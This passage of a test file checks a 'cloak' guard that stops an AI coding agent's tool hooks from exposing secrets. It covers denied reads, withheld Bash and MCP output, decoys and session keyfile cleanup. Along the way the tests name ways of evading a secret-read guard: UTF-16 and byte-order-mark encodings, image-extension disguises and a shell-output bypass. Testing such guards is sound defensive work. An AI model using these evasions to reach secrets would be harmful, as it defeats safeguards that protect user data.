    expect(u8(LONG).length).toBeGreaterThan(2000);
    const r = await read('a.log', cat(u8(LONG), le(SECRET)));
    expect(r.decision).toBe('deny');
  });

  it('denies UTF-8 secrets followed by a long UTF-16LE section', async () => {
    const r = await read('a.log', cat(u8(SECRET), le(LONG)));
    expect(r.decision).toBe('deny');
  });

  it.each([
    ['FE FF', BOM16BE],
    ['FF FE', BOM16LE],
  ])('denies UTF-8 secrets after the bytes %s', async (_name, mark) => {
    // both lengths, so the lenient UTF-16 decode is seen with and without a trailing byte
    for (const tail of ['', '\n']) {
      const r = await read('a.txt', cat(mark, u8(SECRET + tail)));
      expect(r.decision).toBe('deny');
    }
  });

  it('denies plain text secrets in a file with an image extension', async () => {
    await expectSecretDenial('notes.png', u8(SECRET));
  });

  it('allows an empty file and a missing file', async () => {
    expect((await read('empty.txt', Buffer.alloc(0))).resp).toBeNull();
    expect(await hookGuard({ tool_name: 'Read', tool_input: { file_path: join(dir, 'missing') } })).toBeNull();
  });
});

describe('hook guard (PostToolUse output — the shell bypass)', () => {
  it('withholds Bash output that carries real secrets', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: SECRET, stderr: '' },
    });
    const updated = (resp as any).hookSpecificOutput.updatedToolOutput;
    expect(updated.stdout).not.toContain('10.9.9.9');
    expect(updated.stdout).toContain('cloak guard');
    expect(updated.stderr).toBe(''); // empty fields untouched
  });

  it('withholds MCP tool output (content-array shape) that carries secrets', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'mcp__crm__lookup_customer',
      tool_response: [{ type: 'text', text: 'customer ssn 521-22-1234, email jo.smith@bank.com' }],
    });
    const updated = (resp as any).hookSpecificOutput.updatedToolOutput;
    expect(updated[0].type).toBe('text');
    expect(updated[0].text).toContain('cloak guard');
    expect(updated[0].text).not.toContain('521-22-1234');
  });

  it('passes clean output through untouched (no-op)', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: 'all tests passed', stderr: '' },
    });
    expect(resp).toBeNull();
  });

  it('passes decoy-bearing output through — sanitized text must not re-trip the guard', async () => {
    const resp = await hookGuard({
      hook_event_name: 'PostToolUse',
      tool_name: 'Bash',
      tool_response: { stdout: 'login from 198.51.100.7 by casey.rivera@example.net', stderr: '' },
    });
    expect(resp).toBeNull();
  });
});

describe('session key cache', () => {
  it('creates a 0600 keyfile on first use and still round-trips on later calls', async () => {
    const { stat } = await import('node:fs/promises');
    await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const keyPath = process.env.CLOAK_SESSION_BRIDGE + '.key';
    const st = await stat(keyPath);
    expect(st.mode & 0o777).toBe(0o600);
    // Second call must reuse the cached key and keep decoys consistent.
    const again = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: `retry ${SECRET}`, stderr: '' } });
    const out = (again as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    expect(out).not.toContain('10.9.9.9');
  });

  it('recovers from a corrupt keyfile by re-deriving', async () => {
    await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    await writeFile(process.env.CLOAK_SESSION_BRIDGE + '.key', 'garbage', 'utf8');
    const resp = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const out = (resp as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    expect(out).not.toContain('10.9.9.9');
    expect(out).not.toContain('withheld'); // recovered, not failed-closed
  });
});

describe('hook end (SessionEnd)', () => {
  it('deletes the session keyfile and keeps the bridge, which still unlocks with the passphrase', async () => {
    const { stat } = await import('node:fs/promises');
    const { existsSync } = await import('node:fs');
    const san = await hookSanitize({ tool_name: 'Bash', tool_response: { stdout: SECRET, stderr: '' } });
    const decoyed = (san as any).hookSpecificOutput.updatedToolOutput.stdout as string;
    const keyPath = process.env.CLOAK_SESSION_BRIDGE + '.key';
    await stat(keyPath);

    expect(await hookEnd()).toBe(0);
    expect(existsSync(keyPath)).toBe(false);
    expect(existsSync(process.env.CLOAK_SESSION_BRIDGE!)).toBe(true);

    // A resumed session re-derives from the passphrase and restores as before.
    const res = await hookRestore({ tool_name: 'Write', tool_input: { file_path: '/tmp/x', content: decoyed } });
    expect((res as any).hookSpecificOutput.updatedInput.content).toBe(SECRET);
  });

  it('is a no-op without a keyfile or without the session env', async () => {
    expect(await hookEnd()).toBe(0);
    delete process.env.CLOAK_SESSION_BRIDGE;
    expect(await hookEnd()).toBe(0);
  });

  const UUID = '11111111-2222-4333-8444-555555555555';

  it('deletes the keyfile and both forms of its leftover temp files', async () => {
    const { existsSync } = await import('node:fs');
    const bridge = process.env.CLOAK_SESSION_BRIDGE!;
    const doomed = [`${bridge}.key`, `${bridge}.key.${UUID}.tmp`, `${bridge}.key.1234-0.tmp`];
    for (const p of [bridge, ...doomed]) await writeFile(p, 'x');

    expect(await hookEnd()).toBe(0);
    expect(doomed.filter((p) => existsSync(p))).toEqual([]);
    expect(existsSync(bridge)).toBe(true);
  });

  it('deletes leftover temp files with no keyfile and no passphrase', async () => {
    const { existsSync } = await import('node:fs');
    const tmp = `${process.env.CLOAK_SESSION_BRIDGE}.key.${UUID}.tmp`;
    await writeFile(tmp, 'x');
    delete process.env.CLOAK_PASS;

    expect(await hookEnd()).toBe(0);
    expect(existsSync(tmp)).toBe(false);
  });

  it('keeps every other file next to the bridge', async () => {
    const { existsSync } = await import('node:fs');
    await mkdir(join(dir, 'sub'));
    await mkdir(join(dir, `session.cloak.key.${UUID}.tmp`));
    const files = [
      `session.cloak.${UUID}.tmp`,
      `other.cloak.key.${UUID}.tmp`,
      `my-session.cloak.key.${UUID}.tmp`,
      'session.cloak.key.notes.tmp',
      `session.cloak.key.${UUID}.tmp.bak`,
      `session.cloak.key.${UUID}x.tmp`,
      'session.cloak.lock',
      join('sub', `session.cloak.key.${UUID}.tmp`),
    ].map((n) => join(dir, n));
    for (const p of files) await writeFile(p, 'x');

    expect(await hookEnd()).toBe(0);
    expect(files.filter((p) => !existsSync(p))).toEqual([]);
    expect(existsSync(join(dir, `session.cloak.key.${UUID}.tmp`))).toBe(true);
  });

  it('returns 1 with one stderr line and still deletes temp files when the keyfile cannot be deleted', async () => {
    const { existsSync } = await import('node:fs');
    const bridge = process.env.CLOAK_SESSION_BRIDGE!;
    const tmp = `${bridge}.key.${UUID}.tmp`;
    await mkdir(`${bridge}.key`);
    await writeFile(tmp, 'x');

    const stderr = vi.spyOn(process.stderr, 'write').mockImplementation(() => true);
    let code: number;
    let written: string;
    try {
      code = await hookEnd();
      written = stderr.mock.calls.map((c) => String(c[0])).join('');
    } finally {
      stderr.mockRestore();
    }
    expect(code).toBe(1);
    expect(written).toMatch(/^cloak hook end: could not delete every session key file: [^\n]+\n$/);
    expect(existsSync(tmp)).toBe(false);
  });

  it('returns 0 when the bridge directory does not exist', async () => {
    process.env.CLOAK_SESSION_BRIDGE = join(dir, 'missing', 'session.cloak');
    expect(await hookEnd()).toBe(0);
  });
});
